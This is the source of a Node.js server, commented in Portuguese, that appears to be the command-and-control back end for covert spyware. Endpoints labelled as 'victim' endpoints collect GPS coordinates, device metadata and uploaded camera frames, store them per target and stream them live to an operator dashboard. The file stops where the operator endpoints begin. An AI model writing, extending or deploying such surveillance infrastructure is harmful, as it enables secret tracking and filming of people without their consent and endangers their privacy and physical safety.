const express = require('express');
const path = require('path');
const fs = require('fs-extra');
const http = require('http');
const { WebSocketServer, WebSocket } = require('ws');

const app = express();
const PORT = process.env.PORT || 3000;

// Configurações de Diretórios
const DATA_DIR = path.join(__dirname, 'data');
const UPLOADS_DIR = path.join(DATA_DIR, 'uploads');
const CLIENTS_DIR = path.join(DATA_DIR, 'clients');

// Garantir que as pastas existam
[DATA_DIR, UPLOADS_DIR, CLIENTS_DIR].forEach(dir => {
    if (!fs.existsSync(dir)) {
        fs.mkdirSync(dir, { recursive: true });
    }
});

app.use(express.json({ limit: '50mb' }));
app.use(express.static(path.join(__dirname, 'public')));

// Rota Dedicada para o Dashboard do Admin
app.get('/admin', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'dashboard.html'));
});

// Estado em memória dos clientes ativos
const activeClients = new Map(); 

// WebSocket Server
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

wss.on('connection', (ws) => {
    console.log('Operador conectado ao Dashboard');
    
    // Enviar lista de clientes ativos imediatamente
    ws.send(JSON.stringify({ type: 'INIT', clients: Array.from(activeClients.values()) }));

    ws.on('message', (data) => {
        // Lógica futura para comandos (ex: "parar gravação")
        try {
            const msg = JSON.parse(data);
            console.log('Comando do Operador:', msg);
        } catch (e) {
            console.error('Mensagem inválida do Operador');
        }
    });
});

// Função para notificar todos os operadores conectados
function broadcastToOperators(message) {
    const msg = JSON.stringify(message);
    wss.clients.forEach(client => {
        if (client.readyState === WebSocket.OPEN) {
            client.send(msg);
        }
    });
}

// --- ENDPOINTS DA VÍTIMA ---

// 1. Heartbeat/Telemetria
app.post('/api/telemetry', (req, res) => {
    const { id, coords, meta } = req.body;
    
    if (!id) return res.status(400).json({ error: 'ID is required' });

    // Atualizar estado em memória
    const clientState = {
        id,
        lastSeen: Date.now(),
        coords,
        meta,
        isOnline: true
    };
    
    activeClients.set(id, clientState);
    
    // Salvar no disco (log) - Limitado a 100 entradas
    const logFile = path.join(CLIENTS_DIR, `${id}.log.json`);
    let logs = [];
    if (fs.existsSync(logFile)) {
        try { logs = JSON.parse(fs.readFileSync(logFile, 'utf8')); } catch (e) { logs = []; }
    }
    logs.push({ timestamp: new Date().toISOString(), coords, meta });
    if (logs.length > 100) logs.shift();
    fs.writeFileSync(logFile, JSON.stringify(logs, null, 2));

    // Notificar Dashboard
    broadcastToOperators({ type: 'TELEMETRY', clientId: id, payload: clientState });
    
    res.json({ status: 'ok' });
});

// 2. Upload de Frames
app.post('/api/stream/:clientId', express.raw({ type: 'application/octet-stream', limit: '50mb' }), (req, res) => {
    const { clientId } = req.params;
    const { timestamp } = req.query;
    
    if (!req.body) return res.status(400).json({ error: 'No data' });
    
    // Salvar frame
    const fileName = `frame_${clientId}_${timestamp}.jpg`;
    const filePath = path.join(UPLOADS_DIR, fileName);
    fs.writeFileSync(filePath, req.body);
    
    // Limpeza simples: Manter apenas os últimos 20 frames por cliente
    const clientFrames = fs.readdirSync(UPLOADS_DIR)
        .filter(f => f.startsWith(`frame_${clientId}_`))
        .sort();
        
    if (clientFrames.length > 20) {
        // Apagar os mais antigos (primeiros da lista)
        clientFrames.slice(0, clientFrames.length - 20).forEach(oldFrame => {
            fs.unlink(path.join(UPLOADS_DIR, oldFrame), (err) => {
                if (err) console.error('Erro ao apagar frame antigo:', err.message);
            });
        });
    }

    // Notificar Dashboard que há um novo frame
    broadcastToOperators({ 
        type: 'NEW_FRAME', 
        clientId, 
        url: `/uploads/${fileName}`,
        timestamp: parseInt(timestamp)
    });

    res.json({ status: 'ok' });
});

// --- ENDPOINTS DO OPERADOR (DASHBOARD) ---

// Listar todos os clientes conhecidos
